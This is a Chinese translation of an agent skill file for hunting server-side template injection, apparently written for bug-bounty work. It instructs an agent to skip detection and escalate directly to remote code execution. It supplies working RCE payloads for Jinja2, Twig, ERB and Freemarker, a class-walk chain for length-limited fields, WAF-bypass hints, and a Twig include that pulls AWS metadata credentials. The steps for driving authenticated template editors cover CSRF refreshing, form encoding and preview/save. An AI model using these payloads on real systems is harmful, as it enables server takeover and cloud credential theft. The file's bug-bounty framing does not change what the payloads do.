---
name: hunt-ssti
description: "Hunt server-side template injection (SSTI) across Jinja2 (Flask/Django), Twig (Symfony), Freemarker (Java), ERB (Rails), Spring, Velocity, Mako, Thymeleaf, Smarty. Detection probes use double-curly and dollar-curly math expressions evaluated server-side. Once an engine is fingerprinted, escalate to RCE via the engine-specific class-walker, callback-registrar, or Execute-utility patterns documented in disclosed reports. Detection patterns: error messages reveal engine, blank or numeric eval reveals expression mode. Targets: email templates, PDF/report generators, CMS preview features, error pages with user input. Use when hunting RCE via template rendering, when content shows engine fingerprints, when finding endpoints that compose strings with user input before render."
sources: hackerone_public, cve_database, public_research
report_count: 6
---

> 仅供文档查阅的简体中文译本，不是运行时提示词，请勿复制回 skills/ 或 commands/ 目录。英文原文：[skills/hunt-ssti/SKILL.md](../../../../skills/hunt-ssti/SKILL.md)

## 自主测试优先级

**直接升级到 RCE——不要停在算术检测。**

算术探测（`{{7*7}}→49`）确认了注入点，但不是影响的证明。真正的目标是操作系统命令执行。当应用把输入回显回来时（例如在 `<input value="{{7*7}}">` 这样的 HTML 属性内），算术检测还会静默失败，即使存在注入也会产生假阴性。

**攻击顺序：**

1. **先尝试 Jinja2 RCE**（覆盖 Python/Flask——现代 Web 应用中最常见的技术栈）：
   ```
   {{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
2. **如果端点是传统 Web 表单**，以表单编码正文发送——而不是 JSON：
   ```
   Content-Type: application/x-www-form-urlencoded
   field={{config.__class__.__init__.__globals__['os'].popen('id').read()}}
   ```
   表单处理端点会静默忽略 JSON 正文（`request.form['field']` 什么也看不到）。
3. **如果 Jinja2 失败**，尝试 Twig（PHP/Symfony）：`{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}`
4. **退回到算术检测**，仅当 RCE payload 失败时用于给引擎做指纹识别。

**证据：** 响应中出现命令输出（`uid=N(user) gid=...`）即可确认 RCE。如果输出出现在 HTML 中（在 `<div>` 或 `<pre>` 内），那也算数——格式无关紧要，内容是证据。

---

## 14. SSTI——服务端模板注入

> 容易检测，报酬高（$2K–$8K）。直达 RCE 的路径。

### 检测 payload（全部尝试）

```
{{7*7}}          → 49 = Jinja2 / Twig
${7*7}           → 49 = Freemarker / Velocity / Mako (all use ${...})
<%= 7*7 %>       → 49 = ERB (Ruby)
*{7*7}           → 49 = Spring Thymeleaf
{{7*'7'}}        → 7777777 = Jinja2 (Python string repetition); 49 = Twig (numeric coercion of '7'). Differentiates Jinja2 from Twig.
```

### RCE payload

**Jinja2（Python/Flask）：**

```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
```

**Twig（PHP/Symfony）：**

```php
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
```

**ERB（Ruby）：**

```ruby
<%= `id` %>
```

### 长度受限的注入字段（个人资料名、显示名、主题）

当可注入字段限制输入长度时（个人资料名 / 显示名字段通常 ≤30-64 字符），完整的 `os.popen` 单行命令放不下——但检测和类枚举仍然可以。用短探测确认，然后分阶段枚举 gadget 索引，而不是用单个 payload：

```python
{{ '7'*7 }}                                  # detection, fits anywhere
{{ [].__class__.__base__.__subclasses__() }} # dump class list, pick the index for subprocess.Popen/os
{{ ''.__class__.__mro__[1].__subclasses__()[INDEX]('id',shell=True,stdout=-1).communicate() }}
```

反射汇聚点常常是**外发邮件**（渲染你名字的账户更新/确认邮件），而不是网页——要读取邮件正文以查找被求值的输出。已公开披露：#125980（个人资料名 → Jinja2 → 确认邮件，长度受限）。

### 测试位置

```
Name/bio/description fields, email templates, invoice name, PDF generators,
URL path parameters, search queries reflected in results, HTTP headers reflected
```

### CMS /“文档”模板编辑器表单（已认证）

部分 SSTI 存在于已登录的模板编辑器后面（CMS“编辑模板” / 产品模板 / 邮件模板预览）。PortSwigger 的 _“SSTI using documentation”_ 类就是这种形态。有三个方面会破坏天真的尝试：

1. **在触发 RCE 之前先做指纹识别——引擎决定语法。** 不要假定是 Jinja2。探测
   整个矩阵，看哪一个会被求值：

   ```
   ${7*7}  → 49  AND  #{7*7} → 49   ⇒ Freemarker (Java)   ← {{7*7}} does NOTHING here
   {{7*7}} → 49                      ⇒ Jinja2 / Twig
   <%= 7*7 %> → 49                   ⇒ ERB (Ruby)
   *{7*7}  → 49                      ⇒ Thymeleaf (Spring)
   ```

   如果 `{{7*7}}` 原样渲染而 `${7*7}`→49，你面对的是 **Freemarker**——别再发 `{{config...}}` 了。

2. **记录 id 通常是查询参数，而不是正文字段。** 编辑器表单会回发到
   `POST /…/template?productId=N`，id 在 URL 里。正文只携带
   `csrf`、`template` 和 `template-action`（`preview` | `save`）。把 id 放进正文会返回
   `400 "Missing product id"`。因此把 id 留在查询字符串中（`?productId=N`），并发送
   表单编码正文 `csrf=…&template=<PAYLOAD>&template-action=preview`。

3. **每次都重新获取 CSRF，并用 `preview` 迭代。** GET 编辑器页面以读取*新的*
   `csrf` 隐藏字段；`template-action=preview` 会渲染你的 payload 而不持久化（快速反馈
   循环）。只有在 payload 正确之后才切换到 `template-action=save`，然后触发渲染
   （加载使用该模板的公开页面）来执行命令。

   **Freemarker 文档 RCE**（有文档的 `Execute` 工具——这就是预期技术）：

   ```
   <#assign ex="freemarker.template.utility.Execute"?new()>${ ex("id") }
   ```

   Velocity 等价写法：`#set($e="e");$e.getClass().forName("java.lang.Runtime")...`。

---

## 相关技能与利用链

- **`hunt-rce`** — 在 Python/Ruby/PHP/Java 技术栈上，SSTI 是通往 RCE 的最简单路径，因为模板语言本身就暴露了运行时。利用链原语：Jinja2 `{{config.__class__.__init__.__globals__['os'].popen('id').read()}}` 或 Freemarker `<#assign x="freemarker.template.utility.Execute"?new()>${x("id")}` → 以渲染工作进程身份实现未认证 RCE。始终按 指纹识别 → 类遍历 → 命令执行 的顺序升级。
- **`hunt-xss`** — 当模板引擎沙箱化运行时（或你只能拿回渲染后的 HTML 输出）时，同样的 `{{7*7}}` 反射常常仍能得到存储型 XSS。利用链原语：无转义逃逸的沙箱化 Jinja2 SSTI → 向渲染后的邮件模板注入 `<script>` → 存储型 XSS 影响每一个查看消息的收件人。
- **`hunt-ssrf`** — 模板引擎常常在暴露运行时之前先暴露 URL 获取器/过滤器，让你在 RCE 之前先拿到 SSRF。利用链原语：Twig `{{ include('http://169.254.169.254/latest/meta-data/iam/security-credentials/') }}` 或带 `url_for`/自定义过滤器的 Jinja2 → AWS 元数据外带 → 云凭据。
- **`hunt-file-upload`** — 用户上传的 Office 文档、SVG 和邮件模板是常见的 SSTI 表面（服务器会重新渲染它们）。利用链原语：上传一个 DOCX，其 `word/document.xml` 包含 `${T(java.lang.Runtime).getRuntime().exec("id")}` 到 Velocity/Freemarker 驱动的邮件合并中 → RCE。
- **`security-arsenal`** — 取用引擎特定的逃逸 payload 树：Jinja2 类遍历变体（`__subclasses__()[N]` 索引搜寻）、Twig `_self.env` registerUndefinedFilterCallback、Freemarker `?new()` Execute、ERB 反引号、Velocity `$class.inspect`、Smarty `{php}...{/php}`，以及 WAF 绕过变体（`{{request|attr('application')|...}}`、Unicode 转义、`{%print(...)%}`）。
- **`triage-validation`** — 在声称 Critical RCE 之前先应用 Pre-Severity Gate。沙箱化引擎中的 `{{7*7}} → 49` 反射（例如 Twig 沙箱模式、无逃逸的 Jinja2 SandboxedEnvironment）是 Medium SSTI，而不是 Critical RCE。在写报告之前，用唯一标记证明 `id`/OOB DNS 回调。
